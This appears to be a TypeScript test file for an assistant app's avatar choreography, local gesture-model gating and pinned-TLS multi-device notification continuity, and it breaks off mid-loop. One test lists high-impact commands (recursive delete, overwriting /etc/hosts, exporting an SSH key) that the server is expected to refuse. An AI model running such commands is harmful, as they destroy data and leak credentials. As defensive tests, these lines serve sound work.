import { execFile } from "node:child_process";
import { createHash, generateKeyPairSync, randomBytes } from "node:crypto";
import { existsSync } from "node:fs";
import { mkdtemp, readFile, rm, writeFile } from "node:fs/promises";
import http from "node:http";
import https from "node:https";
import { createServer as createNetServer } from "node:net";
import { homedir, tmpdir } from "node:os";
import { join, resolve } from "node:path";
import tls from "node:tls";
import { promisify } from "node:util";
import { afterEach, describe, expect, it, vi } from "vitest";
import {
  parseDiffusionBenchOutput,
  probeLlamaDiffusionCli,
} from "../scripts/eval-llama-diffusion-probe.ts";
import { ConfigStore } from "../src/core/config.ts";
import {
  CONTINUITY_ENDPOINTS,
  FourDeviceLeaseLedger,
  type ContinuityEndpoint,
} from "../src/core/continuity.ts";
import {
  hashApprovalCommand,
  mintCrossDeviceApprovalToken,
} from "../src/core/missionApproval.ts";
import { Station } from "../src/core/station.ts";
import {
  CONTINUITY_STREAM_PATH,
  CONTINUITY_WS_PROTOCOL,
  isXrHighImpactCommand,
  PC_ONLY_ACTION_REJECTED_CODE,
} from "../src/core/stationContinuityWs.ts";
import {
  encodeWsFrame,
  WsFrameDecoder,
} from "../src/core/stationVoiceStream.ts";
import {
  createLoopbackCoSpeechGestureProvider,
  GESTURELSM_BYO_BEAT2_PROFILE,
  MAX_LOOPBACK_NEURAL_RESPONSE_BYTES,
  StreamingCoSpeechGestureAdapter,
} from "../src/renderer/src/neuralFaceGestureAdapters.ts";
import { OculesicsGazeController } from "../src/renderer/src/oculesicsGaze.ts";
import {
  clampUpperBodyPoseForVrm1,
  evaluateVrmWristTorsoClearance,
  ProsodyChoreographyController,
  PROSODY_SPEECH_ACT_TAGS,
} from "../src/renderer/src/prosodyChoreography.ts";
import { testLimit } from "./helpers/testLimit.ts";

const execFileAsync = promisify(execFile);
const ROOT = resolve(import.meta.dirname, "..");

const ipcHandlers = new Map<string, (event: { sender: unknown }, ...args: unknown[]) => unknown>();
vi.mock("electron", () => ({
  ipcMain: {
    handle: (ch: string, fn: (event: { sender: unknown }, ...args: unknown[]) => unknown) => {
      ipcHandlers.set(ch, fn);
    },
    removeHandler: (ch: string) => {
      ipcHandlers.delete(ch);
    },
  },
}));

const activeServers: { close(): Promise<void> | void }[] = [];
const activeDirs: string[] = [];
const activeSockets: tls.TLSSocket[] = [];

afterEach(async () => {
  for (const sock of activeSockets.splice(0)) {
    try {
      sock.destroy();
    } catch {
      // ignore
    }
  }
  for (const srv of activeServers.splice(0)) {
    await Promise.resolve(srv.close()).catch(() => undefined);
  }
  for (const dir of activeDirs.splice(0)) {
    await rm(dir, { recursive: true, force: true }).catch(() => undefined);
  }
  ipcHandlers.clear();
});

function pickFreePort(): Promise<number> {
  return new Promise((resolvePort, rejectPort) => {
    const srv = createNetServer();
    srv.unref();
    srv.once("error", rejectPort);
    srv.listen(0, "127.0.0.1", () => {
      const addr = srv.address();
      const port = typeof addr === "object" && addr ? addr.port : 0;
      srv.close(() => resolvePort(port));
    });
  });
}

async function startLiveStation(): Promise<{
  station: Station;
  port: number;
  certSha256: string;
  token: string;
  session: string;
  deviceId: string;
}> {
  const dir = await mkdtemp(join(tmpdir(), "astra-v74-station-"));
  activeDirs.push(dir);
  const port = await pickFreePort();
  const station = new Station({
    dir,
    port,
    mdns: false,
    onSay: () => true,
    onStop: () => undefined,
  });
  await station.start();
  activeServers.push({ close: () => station.stop() });
  const certSha256 = (station.fingerprint() ?? "").replace(/:/g, "").toUpperCase();
  expect(certSha256).toMatch(/^[0-9A-F]{64}$/);

  const testPassword = "v74-xr-station-test-password-123";
  await station.setAccount("captain", testPassword);

  // Pair an owner device over pinned HTTPS
  const { code } = station.beginPairing();
  const pairRes = await pinnedHttpsJson(port, certSha256, "/pair", {
    method: "POST",
    body: { code, name: "Galaxy XR Owner" },
  });
  expect(pairRes.status).toBe(200);
  const token = String(pairRes.json["token"] ?? "");
  const deviceId = String((pairRes.json["device"] as { id?: string } | undefined)?.id ?? "");

  const signInRes = await pinnedHttpsJson(port, certSha256, "/sign-in", {
    method: "POST",
    token,
    body: { username: "captain", password: testPassword },
  });
  expect(signInRes.status).toBe(200);
  const session = String(signInRes.json["session"] ?? "");

  return { station, port, certSha256, token, session, deviceId };
}

function pinnedHttpsJson(
  port: number,
  expectedCertSha256: string,
  path: string,
  options: {
    method?: string;
    token?: string;
    session?: string;
    body?: Record<string, unknown>;
  } = {},
): Promise<{ status: number; json: Record<string, unknown> }> {
  return new Promise((resolveReq, rejectReq) => {
    const bodyStr = options.body ? JSON.stringify(options.body) : "";
    const req = https.request(
      {
        host: "127.0.0.1",
        port,
        path,
        method: options.method ?? "GET",
        rejectUnauthorized: false,
        checkServerIdentity: (_host, cert) => {
          const actual = createHash("sha256").update(cert.raw).digest("hex").toUpperCase();
          if (actual !== expectedCertSha256.toUpperCase()) {
            return new Error(`Pinned TLS SHA-256 mismatch: expected ${expectedCertSha256}, got ${actual}`);
          }
          return undefined;
        },
        headers: {
          Accept: "application/json",
          ...(bodyStr
            ? {
                "Content-Type": "application/json",
                "Content-Length": Buffer.byteLength(bodyStr, "utf8"),
              }
            : {}),
          ...(options.token ? { Authorization: `Bearer ${options.token}` } : {}),
          ...(options.session ? { "X-Session": options.session } : {}),
        },
      },
      (res) => {
        const chunks: Buffer[] = [];
        res.on("data", (c: Buffer) => chunks.push(c));
        res.on("end", () => {
          const raw = Buffer.concat(chunks).toString("utf8");
          let parsed: Record<string, unknown>;
          try {
            parsed = JSON.parse(raw) as Record<string, unknown>;
          } catch {
            parsed = { raw };
          }
          resolveReq({ status: res.statusCode ?? 0, json: parsed });
        });
      },
    );
    req.on("error", rejectReq);
    if (bodyStr) req.write(bodyStr);
    req.end();
  });
}

interface ContinuityWsHandle {
  readonly endpoint: ContinuityEndpoint;
  readonly received: Record<string, unknown>[];
  sendJson(payload: Record<string, unknown>): void;
  waitFor(
    predicate: (msg: Record<string, unknown>) => boolean,
    timeoutMs?: number,
  ): Promise<Record<string, unknown>>;
  close(): void;
}

function connectPinnedContinuityWs(options: {
  port: number;
  expectedCertSha256: string;
  token: string;
  session: string;
  endpoint: Exclude<ContinuityEndpoint, "desktop">;
  roomId?: string;
  satelliteId?: string;
}): Promise<ContinuityWsHandle> {
  return new Promise((resolveWs, rejectWs) => {
    const wsKey = randomBytes(16).toString("base64");
    const socket = tls.connect({
      host: "127.0.0.1",
      port: options.port,
      rejectUnauthorized: false,
    });
    activeSockets.push(socket);

    const received: Record<string, unknown>[] = [];
    const waiters: {
      predicate: (m: Record<string, unknown>) => boolean;
      resolve: (m: Record<string, unknown>) => void;
    }[] = [];
    const decoder = new WsFrameDecoder({ maxFrameBytes: 64 * 1024, requireMasked: false });
    let upgraded = false;
    let headerBuf = Buffer.alloc(0);

    const dispatch = (msg: Record<string, unknown>): void => {
      received.push(msg);
      for (let i = waiters.length - 1; i >= 0; i -= 1) {
        const w = waiters[i];
        if (w && w.predicate(msg)) {
          waiters.splice(i, 1);
          w.resolve(msg);
        }
      }
    };

    const feedWs = (buf: Buffer): void => {
      const { messages } = decoder.push(buf);
      for (const m of messages) {
        if (m.opcode === 0x1) {
          try {
            dispatch(JSON.parse(m.payload.toString("utf8")) as Record<string, unknown>);
          } catch {
            // ignore
          }
        }
      }
    };

    socket.once("secureConnect", () => {
      // Pre-transmit DER SHA-256 verification (PinnedTls parity: verify BEFORE writing any HTTP bytes!)
      const peerCert = socket.getPeerCertificate(false);
      const actualSha = createHash("sha256").update(peerCert.raw).digest("hex").toUpperCase();
      if (actualSha !== options.expectedCertSha256.toUpperCase()) {
        socket.destroy();
        rejectWs(new Error("PRE_TRANSMIT_TLS_PIN_MISMATCH"));
        return;
      }
      const query = new URLSearchParams({
        endpoint: options.endpoint,
        ...(options.roomId ? { roomId: options.roomId } : {}),
        ...(options.satelliteId ? { satelliteId: options.satelliteId } : {}),
      });
      const reqLines = [
        `GET ${CONTINUITY_STREAM_PATH}?${query.toString()} HTTP/1.1`,
        `Host: 127.0.0.1:${options.port}`,
        "Upgrade: websocket",
        "Connection: Upgrade",
        `Sec-WebSocket-Key: ${wsKey}`,
        "Sec-WebSocket-Version: 13",
        `Sec-WebSocket-Protocol: ${CONTINUITY_WS_PROTOCOL}`,
        `Authorization: Bearer ${options.token}`,
        `X-Session: ${options.session}`,
        `X-Astra-Endpoint: ${options.endpoint}`,
        "",
        "",
      ].join("\r\n");
      socket.write(reqLines);
    });

    socket.on("data", (chunk: Buffer) => {
      if (!upgraded) {
        headerBuf = Buffer.concat([headerBuf, chunk]);
        const sepIdx = headerBuf.indexOf("\r\n\r\n");
        if (sepIdx < 0) return;
        const headText = headerBuf.subarray(0, sepIdx).toString("utf8");
        const rest = headerBuf.subarray(sepIdx + 4);
        if (!headText.startsWith("HTTP/1.1 101")) {
          socket.destroy();
          rejectWs(new Error(`WS upgrade failed: ${headText.split("\r\n")[0]}`));
          return;
        }
        upgraded = true;
        const handle: ContinuityWsHandle = {
          endpoint: options.endpoint,
          received,
          sendJson(payload: Record<string, unknown>) {
            const bytes = Buffer.from(JSON.stringify(payload), "utf8");
            const mask = randomBytes(4);
            const masked = Buffer.alloc(bytes.length);
            for (let i = 0; i < bytes.length; i += 1) {
              masked[i] = (bytes[i] ?? 0) ^ (mask[i % 4] ?? 0);
            }
            let header: Buffer;
            if (bytes.length < 126) {
              header = Buffer.from([0x81, 0x80 | bytes.length]);
            } else {
              header = Buffer.alloc(4);
              header[0] = 0x81;
              header[1] = 0x80 | 126;
              header.writeUInt16BE(bytes.length, 2);
            }
            socket.write(Buffer.concat([header, mask, masked]));
          },
          waitFor(predicate, timeoutMs = 5_000) {
            const existing = received.find(predicate);
            if (existing) return Promise.resolve(existing);
            return new Promise((resWait, rejWait) => {
              const t = setTimeout(() => rejWait(new Error("Timed out waiting for WS message")), timeoutMs);
              waiters.push({
                predicate,
                resolve: (msg) => {
                  clearTimeout(t);
                  resWait(msg);
                },
              });
            });
          },
          close() {
            try {
              socket.write(encodeWsFrame(0x8, Buffer.alloc(0)));
              socket.end();
            } catch {
              socket.destroy();
            }
          },
        };
        if (rest.length > 0) feedWs(rest);
        resolveWs(handle);
        return;
      }
      feedWs(chunk);
    });

    socket.once("error", (err) => {
      if (!upgraded) rejectWs(err);
    });
  });
}

describe("Phase v7.4 Track 2: Prosody-Coupled VRM Choreography, Zero-XR station-client-core, XR Glimmer HUD & 5-Endpoint Continuity", () => {
  it("proves 1,000 procedural prosody frames maintain abs(Δ_AV) <= 30 ms, 0 wrist/torso clipping, NaN/Infinity safety, 0 Hz idle settle, and 1-frame Game-Mode fallback", () => {
    const oculesics = new OculesicsGazeController({ idleSettleAfterSec: 0.6, seed: 42 });
    const controller = new ProsodyChoreographyController({ idleSettleAfterSec: 0.6 });

    // 1. Run 1,000 procedural prosody frames across all speech-act tags, pitch sweeps, seated/standing, and shared-attention pointing
    let clippedCount = 0;
    let nonFiniteQuats = 0;
    let pointingFrames = 0;
    for (let i = 0; i < 1_000; i += 1) {
      const act = PROSODY_SPEECH_ACT_TAGS[i % PROSODY_SPEECH_ACT_TAGS.length] ?? "statement";
      const speakingLevel = 0.25 + 0.7 * Math.abs(Math.sin(i * 0.13));
      const pitchHz = 110 + 240 * (0.5 + 0.5 * Math.sin(i * 0.07));
      const audioClockMs = i * 16.667;
      // Inject realistic ±14 ms audio jitter (within 30 ms budget)
      const jitterMs = Math.sin(i * 0.3) * 14;
      const seatedBlend = i % 2 === 0 ? 0.85 : 0.0;

      if (i % 80 === 10) {
        const target = {
          targetKind: i % 160 === 10 ? ("failing_terminal" as const) : ("attention_mark" as const),
          dx: i % 160 === 10 ? 0.8 : -0.75,
          dy: -0.25,
          confidence: 0.95,
          holdSec: 0.8,
        };
        oculesics.setSharedAttentionTarget(target);
        controller.setSharedAttentionTarget(target);
      }

      oculesics.setConversationState("speaking");
      oculesics.step(1 / 60);

      const frame = controller.step(1 / 60, {
        speakingLevel,
        pitchHz,
        speechAct: act,
        emphasis: i % 15 === 0 ? 0.9 : 0.2,
        audioClockMs,
        visualTimestampMs: audioClockMs + jitterMs,
        seatedBlend,
      });

      if (frame.clearance.clipped) clippedCount += 1;
      if (frame.pointTarget === "failing_terminal" || frame.pointTarget === "attention_mark") {
        pointingFrames += 1;
      }
      for (const quat of Object.values(frame.boneRotations)) {
        if (!quat || quat.length !== 4) {
          nonFiniteQuats += 1;
          continue;
        }
        const norm = Math.hypot(quat[0], quat[1], quat[2], quat[3]);
        if (!quat.every(Number.isFinite) || Math.abs(norm - 1) > 1e-4) {
          nonFiniteQuats += 1;
        }
      }
    }

    const telem = controller.getTelemetry();
    expect(clippedCount).toBe(0);
    expect(telem.clippedFrames).toBe(0);
    expect(nonFiniteQuats).toBe(0);
    expect(pointingFrames).toBeGreaterThan(50);
    expect(telem.avSyncWithin30Ms).toBe(true);
    expect(telem.avSyncMaxAbsSkewMs).toBeLessThanOrEqual(30);

    // 1b. Regression: catastrophic +500 ms / +1,500 ms desync MUST be honestly detected (never erased!)
    const desyncCtrl = new ProsodyChoreographyController();
    const d1 = desyncCtrl.step(1 / 60, {
      speakingLevel: 0.8,
      audioClockMs: 1_000,
      visualTimestampMs: 1_500,
    });
    const d2 = desyncCtrl.step(1 / 60, {
      speakingLevel: 0.8,
      audioClockMs: 1_016,
      visualTimestampMs: 2_516,
    });
    expect(d1.avSync.within30MsBudget).toBe(false);
    expect(d2.avSync.within30MsBudget).toBe(false);
    expect(d2.avSync.passRate).toBe(0);
    expect(d2.avSync.maxAbsResidualSkewMs).toBeGreaterThanOrEqual(490);

    // 2. NaN / Infinity / adversarial inward cross-body pose clamping guarantees 0 wrist/torso clipping!
    const hostilePose = clampUpperBodyPoseForVrm1({
      spine: { pitchDeg: Number.NaN, yawDeg: Number.POSITIVE_INFINITY, rollDeg: Number.NEGATIVE_INFINITY },
      leftUpperArm: { pitchDeg: 10, yawDeg: -85, rollDeg: -60 },
      rightUpperArm: { pitchDeg: 10, yawDeg: 85, rollDeg: -60 },
      leftLowerArm: { pitchDeg: 95, yawDeg: -75, rollDeg: Number.NaN },
      rightLowerArm: { pitchDeg: 95, yawDeg: 75, rollDeg: Number.POSITIVE_INFINITY },
      leftHand: { pitchDeg: 999, yawDeg: -999, rollDeg: Number.NaN },
      rightHand: { pitchDeg: Number.NEGATIVE_INFINITY, yawDeg: 400, rollDeg: 400 },
    });
    expect(hostilePose.clearance.clipped).toBe(false);
    expect(hostilePose.clearance.minClearanceM).toBeGreaterThanOrEqual(0.02);
    expect(evaluateVrmWristTorsoClearance(hostilePose.eulerDegrees).clipped).toBe(false);
    for (const q of Object.values(hostilePose.boneRotations)) {
      expect(q?.every(Number.isFinite)).toBe(true);
    }

    // 3. 0 Hz idle settle: stop speaking and step calm frames -> settles cleanly to 0 Hz!
    controller.setSharedAttentionTarget(null);
    let settledFrame = controller.step(1 / 60, { speakingLevel: 0 });
    for (let i = 0; i < 150; i += 1) {
      settledFrame = controller.step(1 / 60, { speakingLevel: 0 });
      if (settledFrame.idleSettled) break;
    }
    expect(settledFrame.idleSettled).toBe(true);
    expect(settledFrame.recommendedRenderHz).toBe(0);
    expect(Object.keys(settledFrame.boneRotations)).toHaveLength(0);

    // 4. 1-frame Game-Mode fallback from active speech + attached BYO neural adapter!
    const neuralAdapter = new StreamingCoSpeechGestureAdapter({
      engine: "gesturelsm",
      eligibility: {
        userOptIn: true,
        modelProfile: "gesturelsm-byo-beat2",
        byoGestureBeat2LicenseAccepted: true,
        totalVramGb: 24,
        freeVramGb: 18,
        incrementalGpuPowerWatts: 22,
      },
    });
    expect(neuralAdapter.getEligibility().eligible).toBe(true);
    neuralAdapter.pushPoseDeltaFrame({
      timestampMs: Date.now(),
      engine: "gesturelsm",
      bones: { rightUpperArm: { pitchDeg: 25, yawDeg: -5, rollDeg: 14 } },
    });
    controller.attachNeuralGestureAdapter(neuralAdapter);

    // Active speech frame runs neural adapter
    const activeFrame = controller.step(1 / 60, { speakingLevel: 0.8, speechAct: "emphasis" });
    expect(activeFrame.mode).toBe("byo-neural-opt-in");
    expect(activeFrame.recommendedRenderHz).toBe(60);

    // Activate Game Mode -> VERY FIRST frame (1 frame!) drops to 0-VRAM idle fallback!
    controller.setGameModeActive(true);
    const fallbackFrame = controller.step(1 / 60, { speakingLevel: 0.9, speechAct: "emphasis" });
    expect(fallbackFrame.mode).toBe("game-mode-idle-fallback");
    expect(fallbackFrame.gameModeFallbackTriggered).toBe(true);
    expect(fallbackFrame.gameModeFallbackFrames).toBe(1);
    expect(fallbackFrame.idleSettled).toBe(true);
    expect(fallbackFrame.recommendedRenderHz).toBe(0);
    expect(Object.keys(fallbackFrame.boneRotations)).toHaveLength(0);
    expect(neuralAdapter.getEligibility().eligible).toBe(false);
    expect(neuralAdapter.step(1 / 60, { speakingLevel: 0.9 }).source).toBe("heuristic-zero-vram");
  });

  it("enforces BYO GestureLSM >= 16 GB / <= 40 W / BEAT2 ack gates and blocks 307 redirects and >64 KiB chunk-bombs fail-closed", async () => {
    expect(GESTURELSM_BYO_BEAT2_PROFILE.optInByo).toBe(true);
    expect(GESTURELSM_BYO_BEAT2_PROFILE.bundledDefaultEligible).toBe(false);
    expect(GESTURELSM_BYO_BEAT2_PROFILE.minVramGb).toBe(16);
    expect(GESTURELSM_BYO_BEAT2_PROFILE.maxIncrementalGpuPowerWatts).toBe(40);

    // Missing BEAT2 acknowledgement -> ineligible
    const noAck = new StreamingCoSpeechGestureAdapter({
      engine: "gesturelsm",
      eligibility: {
        userOptIn: true,
        modelProfile: "gesturelsm-byo-beat2",
        byoGestureBeat2LicenseAccepted: false,
        totalVramGb: 24,
        freeVramGb: 16,
        incrementalGpuPowerWatts: 20,
      },
    });
    expect(noAck.getEligibility().eligible).toBe(false);
    expect(noAck.getEligibility().reason).toContain("byoGestureBeat2LicenseAccepted");

    // < 16 GB GPU -> ineligible
    const smallGpu = new StreamingCoSpeechGestureAdapter({
      engine: "gesturelsm",
      eligibility: {
        userOptIn: true,
        modelProfile: "gesturelsm-byo-beat2",
        byoGestureBeat2LicenseAccepted: true,
        totalVramGb: 12,
        freeVramGb: 8,
        incrementalGpuPowerWatts: 18,
      },
    });
    expect(smallGpu.getEligibility().eligible).toBe(false);

    // > 40 W power draw -> ineligible
    const hotPower = new StreamingCoSpeechGestureAdapter({
      engine: "gesturelsm",
      eligibility: {
        userOptIn: true,
        modelProfile: "gesturelsm-byo-beat2",
        byoGestureBeat2LicenseAccepted: true,
        totalVramGb: 24,
        freeVramGb: 16,
        incrementalGpuPowerWatts: 45,
      },
    });
    expect(hotPower.getEligibility().eligible).toBe(false);

    // Non-loopback URL rejected fail-closed
    expect(createLoopbackCoSpeechGestureProvider("https://remote.example/gesture")).toBeNull();

    // Real local loopback HTTP server testing: valid JSON, 307 redirect rejection, and chunk-bomb (>64 KiB) rejection!
    const server = http.createServer((req, res) => {
      if (req.url === "/redirect") {
        res.writeHead(307, { Location: "http://127.0.0.1:9999/other" });
        res.end();
        return;
      }
      if (req.url === "/chunkbomb") {
        res.writeHead(200, { "Content-Type": "application/json" });
        // Stream > MAX_LOOPBACK_NEURAL_RESPONSE_BYTES without content-length
        const filler = "x".repeat(16 * 1024);
        for (let i = 0; i < 6; i += 1) {
          res.write(filler);
        }
        res.end();
        return;
      }
      res.writeHead(200, { "Content-Type": "application/json" });
      res.end(
        JSON.stringify({
          timestampMs: Date.now(),
          engine: "gesturelsm",
          provider: "byo-gesturelsm-local",
          modelBackend: "pytorch-cuda",
          bones: { rightUpperArm: { pitchDeg: 22, yawDeg: -6, rollDeg: 12 } },
        }),
      );
    });
    await new Promise<void>((r) => server.listen(0, "127.0.0.1", r));
    activeServers.push({ close: () => new Promise<void>((r) => server.close(() => r())) });
    const addr = server.address();
    const port = typeof addr === "object" && addr ? addr.port : 0;
    expect(port).toBeGreaterThan(0);

    const baseElig = {
      userOptIn: true,
      modelProfile: "gesturelsm-byo-beat2" as const,
      byoGestureBeat2LicenseAccepted: true,
      totalVramGb: 24,
      freeVramGb: 16,
      incrementalGpuPowerWatts: 25,
    };

    // Valid loopback sidecar works
    const okAdapter = new StreamingCoSpeechGestureAdapter({
      engine: "gesturelsm",
      eligibility: { ...baseElig, inferenceEndpointUrl: `http://127.0.0.1:${port}/ok` },
    });
    expect(await okAdapter.requestNeuralGestureFrame({ speakingLevel: 0.75, phrasePhaseSec: 0.4 })).toBe(true);
    expect(okAdapter.getTelemetry().inferenceSource).toBe("loopback-neural");
    expect(okAdapter.getTelemetry().modelBackend).toBe("pytorch-cuda");

    // 307 redirect MUST fail closed (`redirect: "error"`) -> fallback to 0-VRAM heuristics
    const redirAdapter = new StreamingCoSpeechGestureAdapter({
      engine: "gesturelsm",
      eligibility: { ...baseElig, inferenceEndpointUrl: `http://127.0.0.1:${port}/redirect` },
    });
    expect(await redirAdapter.requestNeuralGestureFrame({ speakingLevel: 0.75, phrasePhaseSec: 0.4 })).toBe(false);
    expect(redirAdapter.getTelemetry().inferenceSource).toBe("heuristic-zero-vram");
    expect(redirAdapter.getTelemetry().consecutiveFailures).toBe(1);

    // Chunk-bomb (> 64 KiB) MUST fail closed -> fallback to 0-VRAM heuristics
    expect(MAX_LOOPBACK_NEURAL_RESPONSE_BYTES).toBe(64 * 1024);
    const bombAdapter = new StreamingCoSpeechGestureAdapter({
      engine: "gesturelsm",
      eligibility: { ...baseElig, inferenceEndpointUrl: `http://127.0.0.1:${port}/chunkbomb` },
    });
    expect(await bombAdapter.requestNeuralGestureFrame({ speakingLevel: 0.75, phrasePhaseSec: 0.4 })).toBe(false);
    expect(bombAdapter.getTelemetry().inferenceSource).toBe("heuristic-zero-vram");
    expect(bombAdapter.getTelemetry().consecutiveFailures).toBe(1);

    // Regression: hostile BYO neural torso-clipping pose MUST be FK-clamped out of torso & emit real eulerDegrees/clearance
    const hostileByoAdapter = new StreamingCoSpeechGestureAdapter({
      engine: "gesturelsm",
      eligibility: { ...baseElig },
    });
    const hostileBones = {
      leftUpperArm: { pitchDeg: 35, yawDeg: -45, rollDeg: -42 },
      leftLowerArm: { pitchDeg: 85, yawDeg: -20, rollDeg: -15 },
    };
    // Confirm the raw pose genuinely clips deep inside the torso before clamping!
    expect(evaluateVrmWristTorsoClearance(hostileBones).clipped).toBe(true);
    expect(
      hostileByoAdapter.pushPoseDeltaFrame({
        timestampMs: Date.now(),
        engine: "gesturelsm",
        bones: hostileBones,
      }),
    ).toBe(true);
    const byoChoreo = new ProsodyChoreographyController();
    byoChoreo.attachNeuralGestureAdapter(hostileByoAdapter);
    let lastByoFrame = byoChoreo.step(1 / 60, { speakingLevel: 0.9, audioClockMs: 16 });
    for (let f = 1; f < 40; f += 1) {
      lastByoFrame = byoChoreo.step(1 / 60, { speakingLevel: 0.9, audioClockMs: (f + 1) * 16 });
    }
    expect(lastByoFrame.mode).toBe("byo-neural-opt-in");
    expect(Object.keys(lastByoFrame.eulerDegrees).length).toBeGreaterThan(0);
    expect(lastByoFrame.clearance.clipped).toBe(false);
    expect(lastByoFrame.clearance.minClearanceM).toBeGreaterThanOrEqual(0);
    expect(evaluateVrmWristTorsoClearance(lastByoFrame.eulerDegrees).clipped).toBe(false);
  });

  it(
    "connects live pinned-TLS/WS xr_hud client to real Station, proves 0 duplicates across all 5 endpoints, safe 1-tap approval, and fail-closed 403 pcOnly refusal",
    async () => {
      const { station, port, certSha256, token, session } = await startLiveStation();

      // 1. Pre-transmit SHA-256 pin mismatch MUST abort TLS handshake fail-closed!
      const badPin = "0".repeat(64);
      await expect(
        connectPinnedContinuityWs({
          port,
          expectedCertSha256: badPin,
          token,
          session,
          endpoint: "xr_hud",
        }),
      ).rejects.toThrow(/PRE_TRANSMIT_TLS_PIN_MISMATCH/);

      // 2. Connect all 4 remote TLS/WS endpoints (phone, watch, room_voice_pe, xr_hud) with valid DER SHA-256 pin
      const phoneWs = await connectPinnedContinuityWs({
        port,
        expectedCertSha256: certSha256,
        token,
        session,
        endpoint: "phone",
      });
      const watchWs = await connectPinnedContinuityWs({
        port,
        expectedCertSha256: certSha256,
        token,
        session,
        endpoint: "watch",
      });
      const roomWs = await connectPinnedContinuityWs({
        port,
        expectedCertSha256: certSha256,
        token,
        session,
        endpoint: "room_voice_pe",
        roomId: "studio",
        satelliteId: "pe-studio",
      });
      const xrWs = await connectPinnedContinuityWs({
        port,
        expectedCertSha256: certSha256,
        token,
        session,
        endpoint: "xr_hud",
      });

      await Promise.all([
        phoneWs.waitFor((m) => m["type"] === "hello"),
        watchWs.waitFor((m) => m["type"] === "hello"),
        roomWs.waitFor((m) => m["type"] === "hello"),
        xrWs.waitFor((m) => m["type"] === "hello"),
      ]);

      // 3. Register presence across all 5 endpoints -> desktop away, phone locked, xr_hud worn, watch on wrist, room active
      station.leaseLedger.recordPresence({
        endpoint: "desktop",
        active: false,
        screenLocked: true,
      });
      phoneWs.sendJson({ type: "presence", endpoint: "phone", active: true, unlocked: false });
      watchWs.sendJson({ type: "presence", endpoint: "watch", active: true, wristOn: true });
      roomWs.sendJson({
        type: "presence",
        endpoint: "room_voice_pe",
        active: true,
        roomId: "studio",
        satelliteId: "pe-studio",
      });
      xrWs.sendJson({ type: "presence", endpoint: "xr_hud", active: true, glassesWorn: true });
      await xrWs.waitFor((m) => m["type"] === "presence_ack" && m["endpoint"] === "xr_hud");

      // Active endpoint MUST resolve exclusively to xr_hud (rank 2 beats watch=3 & room=4 when desktop/phone locked!)
      expect(station.leaseLedger.resolveActiveEndpoint().endpoint).toBe("xr_hud");
      expect(CONTINUITY_ENDPOINTS).toEqual(["desktop", "phone", "watch", "room_voice_pe", "xr_hud"]);

      // Issue alert -> ONLY xr_hud receives lease_notification (0 duplicates on phone/watch/room/desktop!)
      const desktopReceived: string[] = [];
      const unsub = station.leaseLedger.subscribe((ev) => {
        if (ev.type === "lease_issued" && ev.lease.targetEndpoint === "desktop") {
          desktopReceived.push(ev.lease.notificationId);
        }
      });
      const issued = station.leaseLedger.issueLease({
        notificationId: "xr_alert_001",
        category: "reminder",
        urgency: "timely",
        title: "Standup in 5m",
        body: "Engineering sync starts at 10:00 AM.",
      });
      expect(issued.delivered).toBe(true);
      expect(issued.lease?.targetEndpoint).toBe("xr_hud");
      expect(issued.payload?.payloadMode).toBe("hud_glance");

      // Re-issuing same notificationId MUST be deduplicated (0 duplicates!)
      const dup = station.leaseLedger.issueLease({
        notificationId: "xr_alert_001",
        category: "reminder",
        urgency: "timely",
        title: "Standup in 5m",
      });
      expect(dup.delivered).toBe(false);
      expect(dup.duplicate).toBe(true);

      const xrNotif = await xrWs.waitFor(
        (m) => m["type"] === "lease_notification" && (m["lease"] as Record<string, unknown>)?.["notificationId"] === "xr_alert_001",
      );
      expect((xrNotif["payload"] as Record<string, unknown>)["payloadMode"]).toBe("hud_glance");

      // Verify ZERO duplicate deliveries across the other 4 endpoints
      await new Promise((r) => setTimeout(r, 80));
      const countNotif = (arr: Record<string, unknown>[], id: string) =>
        arr.filter(
          (m) =>
            m["type"] === "lease_notification" &&
            (m["lease"] as Record<string, unknown>)?.["notificationId"] === id,
        ).length;
      expect(countNotif(xrWs.received, "xr_alert_001")).toBe(1);
      expect(countNotif(phoneWs.received, "xr_alert_001")).toBe(0);
      expect(countNotif(watchWs.received, "xr_alert_001")).toBe(0);
      expect(countNotif(roomWs.received, "xr_alert_001")).toBe(0);
      expect(desktopReceived).toHaveLength(0);

      // Privacy fail-closed: tainted alert MUST remain desktop-only and NEVER reach xr_hud!
      const privLease = station.leaseLedger.issueLease({
        notificationId: "xr_tainted_desktop_only",
        category: "security",
        urgency: "critical",
        title: "Private secret",
        privacy: { tainted: true },
      });
      expect(privLease.lease?.targetEndpoint).toBe("desktop");
      expect(privLease.lease?.privacyConstrainedToDesktop).toBe(true);
      await new Promise((r) => setTimeout(r, 60));
      expect(countNotif(xrWs.received, "xr_tainted_desktop_only")).toBe(0);
      unsub();

      // Dismissing on xr_hud revokes synchronously across Phone/Watch/Room!
      xrWs.sendJson({ type: "dismiss", notificationId: "xr_alert_001", endpoint: "xr_hud" });
      await Promise.all([
        phoneWs.waitFor((m) => m["type"] === "notification_dismissed" && m["notificationId"] === "xr_alert_001"),
        watchWs.waitFor((m) => m["type"] === "notification_dismissed" && m["notificationId"] === "xr_alert_001"),
        roomWs.waitFor((m) => m["type"] === "notification_dismissed" && m["notificationId"] === "xr_alert_001"),
      ]);

      // 4. Safe 1-tap approval card on xr_hud SUCCEEDS with xr_tap cryptographic token!
      const safeAction = station.queueContinuityAction({
        title: "Snooze meeting reminder 5m",
        command: "calendar_snooze_5m",
        pcOnly: false,
        sourceEndpoint: "xr_hud",
      });
      const safeChal = await pinnedHttpsJson(port, certSha256, "/api/continuity/approve/challenge", {
        method: "POST",
        token,
        session,
        body: { id: safeAction.actionId, attestationType: "xr_tap", endpoint: "xr_hud" },
      });
      expect(safeChal.status).toBe(200);
      const safeApprove = await pinnedHttpsJson(port, certSha256, "/api/continuity/approve", {
        method: "POST",
        token,
        session,
        body: {
          approvalId: safeAction.approvalId,
          allow: true,
          endpoint: "xr_hud",
          approvalToken: safeChal.json["approvalToken"],
        },
      });
      expect(safeApprove.status).toBe(200);
      expect(safeApprove.json["ok"]).toBe(true);

      // 5. High-impact pcOnly exclusions (shell / file-write / credential / payment) MUST be rejected fail-closed (403)!
      const highImpactCases = [
        { title: "Run build shell", command: "shell: rm -rf /tmp/build", pcOnly: false },
        { title: "Overwrite config", command: "write_file /etc/hosts", pcOnly: false },
        { title: "Read SSH credentials", command: "export_ssh_key id_rsa", pcOnly: false },
        { title: "Send invoice payment", command: "stripe_payment_transfer 250", pcOnly: false },
        { title: "Explicit PC-only action", command: "safe_name", pcOnly: true },
      ];
      for (const hc of highImpactCases) {
        const queued = station.queueContinuityAction({
